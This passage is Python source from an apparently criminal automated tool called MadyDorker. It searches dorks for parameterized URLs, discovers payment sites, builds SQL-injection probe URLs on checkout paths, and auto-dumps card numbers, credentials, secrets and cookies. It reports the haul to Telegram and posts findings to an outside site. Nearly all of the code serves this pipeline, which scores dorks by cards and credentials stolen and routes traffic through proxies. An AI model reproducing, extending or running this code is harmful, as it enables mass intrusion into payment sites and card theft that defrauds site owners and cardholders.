                                if _sm_added >= _sm_limit:
                                    break
                                _sm_u = _sm_u.strip()
                                _has_params = '?' in _sm_u and '=' in _sm_u
                                _has_numeric_path = any(seg.isdigit() for seg in _sm_u.split('/') if seg)
                                if (_has_params or _has_numeric_path) and _sm_u not in self.seen_urls and _sm_u not in all_batch_urls:
                                    all_batch_urls.append(_sm_u)
                                    _sm_added += 1
                            
                            if _sm_added:
                                logger.info(f"[SITEMAP] Mined {_sm_added} parameterized URLs from {_sm_domain}")
                
                if _sm_added > 0:
                    try:
                        await self._send_progress(
                            f"🗺️ <b>Sitemap Mining:</b> +{_sm_added} parameterized URLs extracted"
                        )
                    except Exception:
                        pass
            except Exception as e:
                logger.debug(f"Sitemap mining error: {e}")

            # v5.0: Domain intelligence profiling
            if self.domain_intel:
                try:
                    _profiled_domains = self._profiled_domains
                    for u in all_batch_urls[:5]:
                        from urllib.parse import urlparse as _dp
                        _d = _dp(u).hostname
                        if _d and _d not in _profiled_domains:
                            _profiled_domains.add(_d)
                            profile = await self.domain_intel.profile(
                                _d, session=None
                            )
                            if profile and profile.risk_score > 0.6:
                                logger.info(
                                    f"[INTEL] {_d}: risk={profile.risk_score:.2f} "
                                    f"tech={profile.technologies[:3]} cms={profile.cms}"
                                )
                                # v9.11: Report high-risk domain intel to Telegram
                                try:
                                    _tech_str = ", ".join(profile.technologies[:5]) if profile.technologies else "unknown"
                                    _cms_str = profile.cms or "unknown"
                                    await self._report_dedup(
                                        f"https://{_d}/", "domain_intel", _d,
                                        f"🕵️ <b>Domain Intelligence</b>\n\n"
                                        f"<b>Domain:</b>   <code>{_d}</code>\n"
                                        f"<b>Risk:</b>     {'🔴' if profile.risk_score > 0.8 else '🟡'} {profile.risk_score:.0%}\n"
                                        f"<b>Tech:</b>     {_tech_str}\n"
                                        f"<b>CMS:</b>      {_cms_str}",
                                    )
                                except Exception:
                                    pass
                    self._profiled_domains = _profiled_domains
                except Exception as e:
                    logger.debug(f"Domain intel error: {e}")

            # v5.0: Memory bounds check
            if self.memory_monitor:
                self.memory_monitor.trim_if_needed(caches={
                    "seen_urls": self.seen_urls if hasattr(self, 'seen_urls') and isinstance(self.seen_urls, set) else set(),
                    "_profiled_domains": getattr(self, '_profiled_domains', set()),
                })

            cycle_urls_found += len(all_batch_urls)
            _consecutive_zero_batches = 0  # v10f: reset on success

            # Notify when URLs found
            if len(all_batch_urls) >= 5:
                await self._send_progress(
                    f"🔗 Batch {batch_start//(_dork_batch_size)+1}: <b>{len(all_batch_urls)} new URLs</b> "
                    f"from {len(effective_batch)} dorks"
                )

            # Enforce per-cycle URL cap
            urls_remaining = len(all_batch_urls)
            if _cycle_max_urls > 0:
                urls_remaining = min(
                    urls_remaining,
                    _cycle_max_urls - cycle_urls_processed,
                )
                if urls_remaining <= 0:
                    break
                all_batch_urls = all_batch_urls[:urls_remaining]

            # --- v7.0 Step 9: Feed URLs into consumer queue (producer side) ---
            # Drain priority queue first — high-value URLs get processed first
            _priority_urls = []
            while not self._priority_queue.empty():
                try:
                    item = self._priority_queue.get_nowait()
                    _purl = item.get('url', '') if isinstance(item, dict) else str(item)
                    if _purl and _purl not in self.seen_urls:
                        _priority_urls.append(_purl)
                except Exception:
                    break
            if _priority_urls:
                logger.info(f"[PriorityQ] Injecting {len(_priority_urls)} high-value URLs into queue")

            # Merge dork→URL mapping into cycle-level map for outcome scoring
            _dork_url_map_cycle.update(_dork_url_map)

            # Feed priority URLs first, then regular batch URLs into consumer queue
            # v7.2: Sort batch URLs by priority score (higher = processed first)
            try:
                all_batch_urls = sorted(
                    all_batch_urls,
                    key=lambda _u: self._score_url_priority(_u),
                    reverse=True,
                )
            except Exception:
                pass  # Fall back to original order on any error
            _batch_fed = 0
            for url in _priority_urls + list(all_batch_urls):
                if not self.running:
                    break
                await _url_queue.put(url)  # backpressure: blocks if queue is full
                _batch_fed += 1

            # Wait for ALL URLs in this batch to be consumed and processed
            if _batch_fed:
                await _url_queue.join()
                cycle_urls_processed = len(_consumer_counter)

                # v5.0: Outcome-based dork scoring — only score NEW results from this batch
                _batch_results_snapshot = cycle_results[_prev_results_len:]
                _prev_results_len = len(cycle_results)
                try:
                    _dork_outcomes = {}
                    for result in _batch_results_snapshot:
                        if not isinstance(result, dict):
                            continue
                        url = result.get("url", "")
                        dork = _dork_url_map_cycle.get(url)
                        if not dork:
                            continue
                        if dork not in _dork_outcomes:
                            _dork_outcomes[dork] = {"vulns": 0, "cards": 0, "secrets": 0, "creds": 0}
                        o = _dork_outcomes[dork]
                        o["vulns"] += len(result.get("sqli", []))
                        for d in result.get("dumps", []):
                            o["cards"] += d.get("cards", 0)
                            o["creds"] += d.get("creds", d.get("credentials", 0))
                        o["secrets"] += len(result.get("secrets", []))

                    for dork, o in _dork_outcomes.items():
                        if o["vulns"] or o["cards"] or o["secrets"] or o["creds"]:
                            self.db.update_dork_score(
                                dork, 0,
                                vulns=o["vulns"], cards=o["cards"],
                                secrets=o["secrets"], creds=o["creds"]
                            )
                            # v7.0 Step 6: Feed outcomes to in-memory DorkScorer
                            if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                                self.searcher.dork_scorer.record_outcome(
                                    dork,
                                    vulns=o["vulns"], cards=o["cards"],
                                    secrets=o["secrets"], creds=o["creds"],
                                )
                except Exception as e:
                    logger.debug(f"Dork outcome scoring error: {e}")

            # Brief delay between dork batches (much shorter than per-dork delay)
            delay = random.uniform(
                self.config.search_delay_min,
                self.config.search_delay_max,
            )
            await asyncio.sleep(delay)

        # --- v7.9: ALWAYS shut down consumer workers ---
        # This runs after for-loop completes normally or via break.
        # For unhandled exceptions, the start() try/except catches them,
        # which is why we also store _active_consumers for cleanup.
        self._active_url_queue = None
        for _ in range(_num_consumers):
            try:
                await _url_queue.put(self._URL_QUEUE_SENTINEL)
            except Exception:
                pass
        await asyncio.gather(*consumer_tasks, return_exceptions=True)
        # H5 fix: Clear refs AFTER gather completes (was before, causing cleanup race)
        self._active_consumer_tasks = None
        logger.info(
            f"[ProdCon] All {_num_consumers} consumers shut down — "
            f"{len(_consumer_counter)} URLs processed"
        )

        # Save state after cycle
        self._save_state()

        # Clear checkpoint — cycle completed fully
        try:
            self.db.clear_dork_checkpoint()
        except Exception as e:
            logger.debug(f"clearing dork checkpoint: {e}")

        # Count cookies found this cycle
        cookie_count = self.db.get_cookie_count() if hasattr(self, "db") else 0
        b3_count = len(self.db.get_b3_cookies()) if hasattr(self, "db") else 0

        cycle_elapsed = asyncio.get_event_loop().time() - cycle_start_time
        _urls_per_min = cycle_urls_processed / max(cycle_elapsed / 60, 0.1)

        # v7.0 Step 6: Log DorkScorer outcome summary at cycle end
        _dork_scorer_line = ""
        if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
            _ds = self.searcher.dork_scorer.get_outcome_summary()
            if _ds.get("with_outcomes", 0):
                _dork_scorer_line = (
                    f"\n📊 DorkScorer: {_ds['tracked_dorks']} tracked | "
                    f"{_ds['with_outcomes']} productive | "
                    f"V:{_ds['total_vulns']} C:{_ds['total_cards']} "
                    f"S:{_ds['total_secrets']} Cr:{_ds['total_creds']}"
                )

        summary = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Cycle {self.cycle_count} Complete</b> ({cycle_elapsed / 60:.1f}m)\n\n"
            f"<b>Dorks:</b>     {len(cycle_dorks)}/{len(dorks)}\n"
            f"<b>URLs:</b>      {cycle_urls_processed} ({_urls_per_min:.1f}/min)\n"
            f"<b>Findings:</b>  {len(cycle_findings)}\n\n"
            f"<b>Totals (all cycles):</b>\n"
            f"  🌐 Scanned: {self.urls_scanned}\n"
            f"  🔑 Gateways: {len(self.found_gateways)}\n"
            f"  💉 SQLi: {len(self.vulnerable_urls)}\n"
            f"  💳 Cards: {len(self.found_cards)}\n"
            f"  🍪 Cookies: {cookie_count}  |  🔵 B3: {b3_count}"
            f"{_dork_scorer_line}\n"
            f"━━━━━━━━━━━━━━━━━━━━"
        )
        # Append error summary if any errors occurred
        err_summary = self._get_error_summary()
        if err_summary:
            summary += f"\n\n{err_summary}"
        await self._send_progress(summary)
        logger.info(
            f"=== CYCLE {self.cycle_count} COMPLETE ({cycle_elapsed / 60:.1f}m) — "
            f"{cycle_urls_processed} URLs processed ({_urls_per_min:.1f}/min), "
            f"{len(self.found_gateways)} gateways, "
            f"{len(self.vulnerable_urls)} SQLi vulns, "
            f"{self._cycle_errors} errors ==="
        )

    async def _check_proxy_health(self):
        """Async proxy connectivity check — called once at start()."""
        if not self._proxy_check_needed or not self._proxy_test_str:
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                'curl', '-s', '-o', '/dev/null', '-w', '%{http_code}',
                '-x', self._proxy_test_str, '--connect-timeout', '5',
                'https://www.bing.com/search?q=test',
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            try:
                _stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=10)
                _code = _stdout.decode().strip()
            except asyncio.TimeoutError:
                try:
                    proc.kill()
                except ProcessLookupError as _exc:
                    logger.trace(f"Suppressed ProcessLookupError: {_exc}")
                    pass
                _code = '000'
            if _code == '000' or _code == '':
                logger.warning(f"⚠️  PROXY UNREACHABLE (HTTP {_code}) — falling back to direct connections")
                self._proxy_healthy = False
                self.searcher.proxies = []
                self.searcher.proxy_manager = None
                self.proxy_manager = None
            else:
                logger.info(f"✅ Proxy check passed (HTTP {_code})")
        except Exception as e:
            logger.warning(f"⚠️  Proxy health check failed: {e} — falling back to direct")
            self._proxy_healthy = False
            self.searcher.proxies = []
            self.searcher.proxy_manager = None
            self.proxy_manager = None
        finally:
            self._proxy_check_needed = False

    async def start(self):
        """Start the full pipeline in continuous mode."""
        if self.running:
            return

        self.running = True
        self.start_time = datetime.now()

        logger.info(f"🚀 MadyDorker v{VERSION} Starting...")

        # v4.2: Async proxy health check (moved from __init__)
        await self._check_proxy_health()

        # Start proxy manager (load files, health check, background tasks)
        if self.proxy_manager:
            await self.proxy_manager.start(
                initial_health_check=self.config.proxy_health_check
            )
            if self.proxy_manager.has_proxies:
                logger.info(
                    f"🔄 Proxies: {self.proxy_manager.alive_count}/{self.proxy_manager.total} alive"
                )

        # v15.0: Initialize Phase 1 integration bridge (Playwright, Google Search, Async Queue, etc.)
        if HAS_PHASE1 and self.config.phase1_enabled:
            try:
                self.phase1_bridge = await get_phase1_bridge(
                    config=self.config,
                    owner_user_id=self.config.owner_user_id,
                    telegram_chat_id=self.config.telegram_group_id or self.config.telegram_chat_id,
                )
                self.phase1_status = self.phase1_bridge.get_status_report()
                if self.phase1_status["healthy"]:
                    logger.info(f"✅ Phase 1 bridge ready: {self.phase1_status['components']}")
                else:
                    logger.warning(f"⚠️  Phase 1 issues: {self.phase1_status['errors']}")
            except Exception as e:
                logger.error(f"Phase 1 initialization failed: {e}")
                self.phase1_bridge = None

        # v15.1: Initialize Phase 2 distributed task queue (Celery + Redis)
        if HAS_PHASE2 and self.config.phase2_enabled:
            try:
                self.phase2_bridge = await get_phase2_bridge(
                    phase1_bridge=self.phase1_bridge,
                )
                self.phase2_status = await self.phase2_bridge.get_status()
                if self.phase2_status.broker_connected:
                    logger.info(
                        f"✅ Phase 2 bridge ready: "
                        f"{self.phase2_status.total_workers} workers, "
                        f"broker connected"
                    )
                else:
                    logger.warning(f"⚠️  Phase 2 broker not connected, falling back to local tasks")
            except Exception as e:
                logger.error(f"Phase 2 initialization failed: {e}")
                self.phase2_bridge = None
        else:
            self.phase2_bridge = None

        # v7.9: All startup work inside try block to prevent silent death
        status_task = None
        export_task = None
        pay_discover_task = None

        try:
            # v7.9: Build master dork pool ONCE — persists across cycles
            total_pool = await self._build_master_dork_pool()
            per_cycle = getattr(self.config, "dorks_per_cycle", 500)

            # Send startup notification
            proxy_status = "Disabled"
            if self.proxy_manager and self.proxy_manager.has_proxies:
                proxy_status = (
                    f"{self.proxy_manager.alive_count}/{self.proxy_manager.total} alive"
                )

            engines = self.config.engines
            _cycle_max_time = getattr(self.config, "cycle_max_time", 3600)
            _cycle_max_urls = getattr(self.config, "cycle_max_urls", 300)
            await self.reporter.report_startup(
                {
                    "Total Dork Pool": f"{total_pool:,}",
                    "Dorks Per Cycle": f"{per_cycle:,}",
                    "Cycle Time Limit": f"{_cycle_max_time}s",
                    "Cycle URL Cap": f"{_cycle_max_urls}",
                    "Concurrent URLs": self.config.concurrent_url_limit,
                    "Engines": f"{len(engines)} ({', '.join(engines)})",
                    "Search Delay": f"{self.config.search_delay_min}-{self.config.search_delay_max}s",
                    "Cycle Delay": f"{self.config.cycle_delay}s",
                    "Proxies": proxy_status,
                    "SQLi": "Enabled" if self.config.sqli_enabled else "Disabled",
                    "Dumper": "Enabled" if self.config.dumper_enabled else "Disabled",
                    "WAF Detection": "Enabled"
                    if self.config.waf_detection_enabled
                    else "Disabled",
                    "Secrets": "Enabled"
                    if self.config.secret_extraction_enabled
                    else "Disabled",
                }
            )

            await self._send_progress(
                f"🚀 <b>Pipeline Started!</b>\n"
                f"Dork Pool: {total_pool:,} | Per Cycle: {per_cycle:,} dorks\n"
                f"⏱ Cycle limit: {_cycle_max_time}s | 🔗 URL cap: {_cycle_max_urls}\n"
                f"Engines: {len(engines)} | Concurrent: {self.config.concurrent_url_limit} URLs\n"
                f"Generating dorks and starting cycle..."
            )

            # Start SkyBin feeder background worker
            if self.skybin_feeder:
                await self.skybin_feeder.start()
                logger.info("🌐 SkyBin feeder started — findings will post to missnull.me")

            # Start status reporter and hourly export
            status_task = asyncio.create_task(self._status_loop())
            export_task = asyncio.create_task(self._export_loop())

            # v3.3: Start autonomous payment discovery loop
            if self.payment_discoverer:
                pay_discover_task = asyncio.create_task(self._payment_discovery_loop())

            # v11: Start dedicated payment site → SQLi → card dump scanner
            pay_scan_task = asyncio.create_task(self._payment_site_scan_loop())
            cycle = 0
            while self.running:
                cycle += 1

                if self.config.max_cycles > 0 and cycle > self.config.max_cycles:
                    logger.info(f"Max cycles ({self.config.max_cycles}) reached")
                    break

                # v11: Inject high-priority payment sites into priority queue at cycle start.
                # The dedicated _payment_site_scan_loop handles the bulk scanning;
                # this injects the TOP unscanned sites with has_params=1 into the
                # priority queue so they get processed alongside dork results.
                try:
                    _top_pay = self.db.get_unscanned_payment_sites(
                        max_age_hours=getattr(self.config, 'pay_rescan_hours', 48),
                        limit=200,
                    )
                    _injected_pay = 0
                    for _ps in _top_pay:
                        if not self.running:
                            break
                        _pay_url = _ps['url']
                        # Ensure URL has params for SQLi testing
                        if '?' not in _pay_url or '=' not in _pay_url:
                            _pay_url = _pay_url + ("&" if "?" in _pay_url else "?") + "id=1"
                        try:
                            self._priority_queue.put_nowait({
                                'url': _pay_url,
                                'source': 'payment_discovery',
                                'priority': max(int((_ps.get('confidence') or 0.5) * 150), 50),
                            })
                            _injected_pay += 1
                        except Exception:
                            break  # Queue full
                    if _injected_pay:
                        logger.info(f"🎯 Injected {_injected_pay} payment sites into priority queue")
                except Exception as e:
                    logger.debug(f"Payment site priority injection error: {e}")

                await self.run_dork_cycle()

                if self.running and self.config.continuous:
                    logger.info(
                        f"Cycle complete, waiting {self.config.cycle_delay}s before next..."
                    )
                    await asyncio.sleep(self.config.cycle_delay)
                else:
                    break

        except asyncio.CancelledError:
            logger.info("Pipeline cancelled")
        except Exception as e:
            logger.error(f"Pipeline error: {e}")
            try:
                await self.reporter.report_error(str(e), "main pipeline")
            except Exception:
                pass
        finally:
            # v7.9: Clean up any orphaned consumer workers from a crashed cycle
            if getattr(self, '_active_consumer_tasks', None):
                logger.info("[ProdCon] Cleaning up orphaned consumer workers...")
                _q = self._active_url_queue
                for _ in range(getattr(self, '_active_num_consumers', 0)):
                    try:
                        await _q.put(self._URL_QUEUE_SENTINEL)
                    except Exception:
                        pass
                await asyncio.gather(*self._active_consumer_tasks, return_exceptions=True)
                self._active_consumer_tasks = None
                self._active_url_queue = None
                logger.info("[ProdCon] Orphaned consumer workers cleaned up")
            # Cancel background tasks (guard against None if startup failed)
            for _t in [status_task, export_task, pay_discover_task]:
                if _t is not None:
                    _t.cancel()
            # Wait for cancelled tasks to finish before closing DB
            _all_tasks = [t for t in [status_task, export_task, pay_discover_task] if t is not None]
            for _t in _all_tasks:
                try:
                    await _t
                except (asyncio.CancelledError, Exception):
                    pass
            # Write final export on shutdown (guarded so db.close always runs)
            try:
                await self._write_export()
            except Exception as e:
                logger.debug(f"Final export error: {e}")
            try:
                self._save_state()
            except Exception as e:
                logger.debug(f"Save state error: {e}")
            # v7.0 F.3: Generate HTML report (v9.6: with LLM narrative)
            try:
                _ts = datetime.now().strftime('%Y%m%d_%H%M%S')
                _html_path = await self.reporter.generate_html_report_async(
                    f"exports/report_{_ts}.html"
                )
                logger.info(f"HTML scan report written: {_html_path}")
            except Exception as e:
                logger.debug(f"HTML report generation error: {e}")
            # F3: Close shared HTTP session in browser engine
            if hasattr(self, "browser_manager") and self.browser_manager:
                try:
                    await self.browser_manager.cleanup()
                except Exception as e:
                    logger.debug(f"Browser engine cleanup error: {e}")
            # F4: Close notifier + key_validator sessions
            if hasattr(self, "notifier") and self.notifier:
                try:
                    await self.notifier.close()
                except Exception as e:
                    logger.debug(f"Notifier close error: {e}")
            # v7.0 F.4: Close webhook notifier session
            if hasattr(self.reporter, "_webhooks"):
                try:
                    await self.reporter._webhooks.close()
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass
            if hasattr(self, "key_validator") and self.key_validator:
                try:
                    await self.key_validator.close()
                except Exception as e:
                    logger.debug(f"KeyValidator close error: {e}")
            # Close shared HTTP session
            if self._shared_session and not self._shared_session.closed:
                try:
                    await self._shared_session.close()
                except Exception as _exc:
                    logger.debug(f"Shared session close error: {_exc}")
            if hasattr(self, "db"):
                self.db.close()
            self.running = False
            logger.info("Pipeline stopped")

    async def stop(self):
        """Stop the pipeline."""
        # v15.0: Shutdown Phase 1 components
        if self.phase1_bridge:
            try:
                await self.phase1_bridge.shutdown()
                logger.info("✅ Phase 1 bridge shut down")
            except Exception as e:
                logger.error(f"Phase 1 shutdown error: {e}")
        
        # v15.1: Shutdown Phase 2 components
        if self.phase2_bridge:
            try:
                await self.phase2_bridge.shutdown()
                logger.info("✅ Phase 2 bridge shut down")
            except Exception as e:
                logger.error(f"Phase 2 shutdown error: {e}")
        
        self.running = False
        self._save_state()
        # Stop SkyBin feeder (flush remaining batch)
        if self.skybin_feeder:
            try:
                await self.skybin_feeder.stop()
            except Exception as e:
                logger.debug(f"SkyBin feeder stop error: {e}")
        # Stop proxy manager background tasks
        if self.proxy_manager:
            await self.proxy_manager.stop()
        # Close notifier session (H6)
        if hasattr(self, "reporter") and hasattr(self.reporter, "_webhooks"):
            try:
                await self.reporter._webhooks.close()
            except Exception as e:
                logger.debug(f"Notifier close error: {e}")
        # Close key_validator session (H3)
        if self.key_validator:
            try:
                await self.key_validator.close()
            except Exception as e:
                logger.debug(f"KeyValidator close error: {e}")
        # Close shared HTTP session
        if self._shared_session and not self._shared_session.closed:
            try:
                await self._shared_session.close()
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        # H6 fix: Close MultiSearch session (searcher)
        if hasattr(self, 'searcher') and self.searcher:
            try:
                await self.searcher.close()
            except Exception as e:
                logger.debug(f"MultiSearch close error: {e}")
        logger.info("Pipeline stop requested")

    async def _status_loop(self):
        """Periodically send status updates (every 15min, only if stats changed)."""
        _last_status_hash = ""
        _maintenance_counter = 0
        while self.running:
            try:
                await asyncio.sleep(900)  # Every 15 minutes
                if self.running:
                    # F7: Run DB maintenance every hour (4 x 15min)
                    _maintenance_counter += 1
                    if _maintenance_counter >= 4:
                        _maintenance_counter = 0
                        try:
                            self.db.maintenance()
                        except Exception as e:
                            logger.debug(f"DB maintenance error: {e}")

                    stats = self.get_stats()
                    # Only send if something actually changed
                    status_hash = f"{stats['urls_scanned']}_{stats['gateways_found']}_{stats['sqli_vulns']}_{stats['secrets_found']}_{stats['cards_found']}"
                    if status_hash == _last_status_hash:
                        continue
                    _last_status_hash = status_hash
                    await self._send_progress(
                        f"📊 <b>Status Update</b>\n"
                        f"⏱ Uptime: {stats.get('uptime', 'N/A')}\n"
                        f"🔄 Cycles: {stats['cycles']} | URLs: {stats['urls_scanned']}\n"
                        f"🔑 Gateways: {stats['gateways_found']} | 💳 Cards: {stats['cards_found']}\n"
                        f"🔓 SQLi: {stats['sqli_vulns']} | 🔐 Secrets: {stats['secrets_found']}"
                    )
                    await self.reporter.report_status(
                        {
                            "Cycle": self.cycle_count,
                            "Seen Domains": len(self.seen_domains),
                            "Found Gateways": len(self.found_gateways),
                            "Found Cards": len(self.found_cards),
                        }
                    )
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Status loop error: {e}")

    async def _send_export_file(self, filepath: str):
        """Send an export file to the chat via Telegram."""
        if not self._chat_id:
            return
        stats = self.get_stats()
        caption = (
            f"📁 Auto-Export (every {self._auto_export_threshold} hits)\n"
            f"URLs: {stats['urls_scanned']} | "
            f"SQLi: {stats['sqli_vulns']} | "
            f"Secrets: {stats['secrets_found']} | "
            f"Gateways: {stats['gateways_found']} | "
            f"Cards: {stats['cards_found']}"
        )
        try:
            from telegram import Bot

            bot = Bot(token=self.reporter.bot_token)
            with open(filepath, "rb") as f:
                await bot.send_document(
                    chat_id=self._chat_id,
                    document=f,
                    filename=os.path.basename(filepath),
                    caption=caption,
                )
            logger.info(f"Auto-export sent: {os.path.basename(filepath)}")
        except Exception as e:
            logger.debug(f"Auto-export send failed: {e}")
            await self._send_progress(
                f"📁 <b>Auto-Export Saved</b>\n"
                f"<code>{os.path.basename(filepath)}</code>\n"
                f"{caption}"
            )

    async def _export_loop(self):
        """Export a .txt report every hour with all findings."""
        while self.running:
            try:
                await asyncio.sleep(3600)  # Every 1 hour
                if self.running:
                    filepath = await self._write_export()
                    if filepath:
                        # Text summary
                        await self._send_progress(
                            f"📁 <b>Hourly Export Saved</b>\n"
                            f"<code>{os.path.basename(filepath)}</code>\n"
                            f"SQLi: {len(self.vulnerable_urls)} | "
                            f"Secrets: {len(self.found_secrets)} | "
                            f"Gateways: {len(self.found_gateways)} | "
                            f"Cards: {len(self.found_cards)}"
                        )
                        # Send .txt file as document attachment
                        await self._send_export_file(filepath)
                        # Also send to report group
                        if self._report_chat_id:
                            await self._send_to_report_group(
                                f"📁 <b>Hourly Export #{self._export_counter}</b>\n"
                                f"⏱ Uptime: {self.get_stats().get('uptime', 'N/A')}\n"
                                f"URLs scanned: {self.urls_scanned}\n"
                                f"🔓 SQLi: {len(self.vulnerable_urls)}\n"
                                f"🔐 Secrets: {len(self.found_secrets)}\n"
                                f"🔑 Gateways: {len(self.found_gateways)}\n"
                                f"💳 Cards: {len(self.found_cards)}\n"
                                f"File: <code>{os.path.basename(filepath)}</code>"
                            )
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Export loop error: {e}")

    async def _payment_discovery_loop(self):
        """Autonomous payment site discovery v2 — adaptive interval, all 10 phases."""
        _base_interval = getattr(self.config, 'pay_discovery_interval', 7200)
        _initial_delay = 300  # 5 min delay to let pipeline warm up first
        _consecutive_errors = 0  # v10h: exponential backoff on failures

        await asyncio.sleep(_initial_delay)

        while self.running:
            try:
                logger.info("[PayDiscover] 🎯 Starting autonomous discovery cycle v2...")

                async def _progress(msg):
                    await self._send_progress(msg)

                # All 10 phases: dorks, ct, tech, verify, backlinks, directories,
                #                 wayback, sitemaps, deep_checkout, form_analysis
                all_methods = [
                    "dorks", "ct", "tech", "verify",
                    "backlinks", "directories",
                    "wayback", "sitemaps", "deep_checkout", "form_analysis",
                ]

                results = await self.payment_discoverer.run_full_discovery(
                    methods=all_methods,
                    report_callback=_progress,
                )

                if results:
                    # Persist all discoveries to DB
                    known = set(self.db.get_payment_site_domains())
                    new_count = 0
                    for site in results:
                        try:
                            if site.domain not in known:
                                new_count += 1
                                known.add(site.domain)
                            self.db.save_payment_site(
                                domain=site.domain,
                                url=site.url,
                                gateway=site.gateway,
                                method=site.method,
                                confidence=site.confidence,
                                has_params=site.has_params,
                                html_matches=site.html_matches,
                            )
                        except Exception as e:
                            logger.debug(f"[PayDiscover] DB save error: {e}")

                    # Refresh priority domain cache
                    self._payment_domains = self.db.get_payment_site_domains()

                    # Inject high-value checkout URLs into scanner queue
                    high_value = self.payment_discoverer.get_high_value_sites(min_value=0.5)
                    if high_value:
                        injected = 0
                        for site in high_value[:50]:
                            for url in (site.checkout_urls + site.form_actions):
                                if '?' in url or '=' in url:
                                    try:
                                        self._priority_queue.put_nowait({
                                            'url': url,
                                            'source': 'payment_checkout',
                                            'priority': int(site.value_score * 100),
                                        })
                                        injected += 1
                                    except Exception as e:
                                        logger.debug(f"injecting site into queue: {e}")
                        if injected:
                            logger.info(f"[PayDiscover] Injected {injected} checkout URLs into scanner queue")

                    # Calculate adaptive interval for next run
                    _interval = self.payment_discoverer.get_adaptive_interval(_base_interval)

                    total = self.db.payment_site_count()
                    sites_with_forms = sum(1 for s in results if s.form_actions)
                    avg_value = sum(s.value_score for s in results) / max(len(results), 1)
                    yield_rate = self.payment_discoverer.dork_scorer.get_yield_rate()

                    await self._send_progress(
                        f"🎯 <b>Auto-Discovery v2 Complete</b>\n\n"
                        f"💳 New sites: <b>{new_count}</b>\n"
                        f"📦 Total DB: <b>{total}</b>\n"
                        f"📝 With forms: <b>{sites_with_forms}</b>\n"
                        f"💎 Avg value: <b>{avg_value:.0%}</b>\n"
                        f"📈 Yield rate: <b>{yield_rate:.1%}</b>\n"
                        f"⏰ Next in {_interval // 3600}h {(_interval % 3600) // 60}m"
                    )
                else:
                    _interval = self.payment_discoverer.get_adaptive_interval(_base_interval)

                logger.info(f"[PayDiscover] Cycle done. Next in {_interval}s. "
                           f"Total payment sites: {self.db.payment_site_count()}")
                _consecutive_errors = 0  # v10h: reset on successful cycle

            except asyncio.CancelledError:
                break
            except Exception as e:
                _consecutive_errors += 1
                # v10h: Exponential backoff — 2x base on 1st error, capped at 8x
                _backoff_multiplier = min(2 ** _consecutive_errors, 8)
                _interval = _base_interval * _backoff_multiplier
                logger.error(f"[PayDiscover] Loop error (streak={_consecutive_errors}, "
                             f"next in {_interval}s): {e}", exc_info=True)

            # Adaptive wait for next discovery cycle
            await asyncio.sleep(_interval)

    # ──────────────────────────────────────────────────────────
    # v11: Dedicated Payment Site → SQLi → Card Dump Scanner
    # Feeds stored payment sites from DB through the full pipeline
    # with constructed probe URLs for maximum injection coverage.
    # ──────────────────────────────────────────────────────────

    async def _payment_site_scan_loop(self):
        """Dedicated loop to scan stored payment sites for SQLi and card data.

        Runs every ~20 min, pulls unscanned/stale payment sites from DB,
        constructs probe URLs with injection parameters (checkout paths,
        common e-commerce params), and feeds each through the full
        process_url pipeline (WAF → cookies → SQLi → auto-dump → cards).
        """
        _interval = getattr(self.config, 'pay_scan_interval', 1200)  # 20 min default
        _batch_size = getattr(self.config, 'pay_scan_batch', 500)
        _initial_delay = 120  # 2 min — short warmup, 59K backlog needs processing now
        _max_concurrent = getattr(self.config, 'pay_scan_concurrent', 30)

        # Common e-commerce paths with test parameters for probe URL construction
        # Ordered by likelihood of hitting injectable custom backends
        _PROBE_PATHS = [
            "/index.php?id=1",
            "/products.php?id=1",
            "/product.php?id=1",
            "/shop.php?id=1",
            "/cart.php?id=1",
            "/checkout.php?id=1",
            "/catalog.php?id=1",
            "/order.php?id=1",
            "/category.php?id=1",
            "/item.php?id=1",
            "/detail.php?id=1",
            "/view.php?id=1",
            "/product?id=1",
            "/checkout?id=1",
            "/?id=1",
        ]

        await asyncio.sleep(_initial_delay)
        logger.info("[PayScan] 🎯 Payment site scanner loop started")

        while self.running:
            try:
                unscanned = self.db.get_unscanned_payment_sites(
                    max_age_hours=getattr(self.config, 'pay_rescan_hours', 48),
                    limit=_batch_size,
                )

                if not unscanned:
                    logger.info("[PayScan] No unscanned payment sites — sleeping")
                    await asyncio.sleep(_interval)
                    continue

                _total_db = self.db.payment_site_count()

                # Compute batch stats for soft-target visibility
                _php_asp_count = sum(1 for s in unscanned if '.php' in s['url'].lower() or '.asp' in s['url'].lower())
                _param_count = sum(1 for s in unscanned if s.get('has_params'))
                _avg_score = sum(s.get('target_score', 0) for s in unscanned) / max(len(unscanned), 1)
                _top_gw = {}
                for s in unscanned:
                    gw = s.get('gateway', 'Unknown')
                    _top_gw[gw] = _top_gw.get(gw, 0) + 1
                _top3_gw = ', '.join(f"{k}({v})" for k, v in sorted(_top_gw.items(), key=lambda x: -x[1])[:3])

                logger.info(
                    f"[PayScan] 🎯 Scanning batch of {len(unscanned)} / {_total_db} total | "
                    f"PHP/ASP={_php_asp_count} params={_param_count} avg_score={_avg_score:.0f} | {_top3_gw}"
                )

                await self._send_progress(
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"🎯💰 <b>Payment Site Scanner v11</b>\n\n"
                    f"<b>Batch:</b> {len(unscanned)} sites\n"
                    f"<b>Total in DB:</b> {_total_db:,}\n"
                    f"<b>PHP/ASP targets:</b> {_php_asp_count}\n"
                    f"<b>With params:</b> {_param_count}\n"
                    f"<b>Avg target score:</b> {_avg_score:.0f}\n"
                    f"<b>Top gateways:</b> {_top3_gw}\n"
                    f"<b>Probing:</b> up to 4 URLs/site\n"
                    f"━━━━━━━━━━━━━━━━━━━━"
                )

                # Snapshot counters before this batch to detect new findings
                _sqli_before = len(self.vulnerable_urls)
                _cards_before = len(self.found_cards)
                _total_probes = 0

                # Process sites in sub-batches to control concurrency
                for chunk_start in range(0, len(unscanned), _max_concurrent):
                    if not self.running:
                        break

                    sub_batch = unscanned[chunk_start:chunk_start + _max_concurrent]
                    tasks = []
                    _chunk_results = []
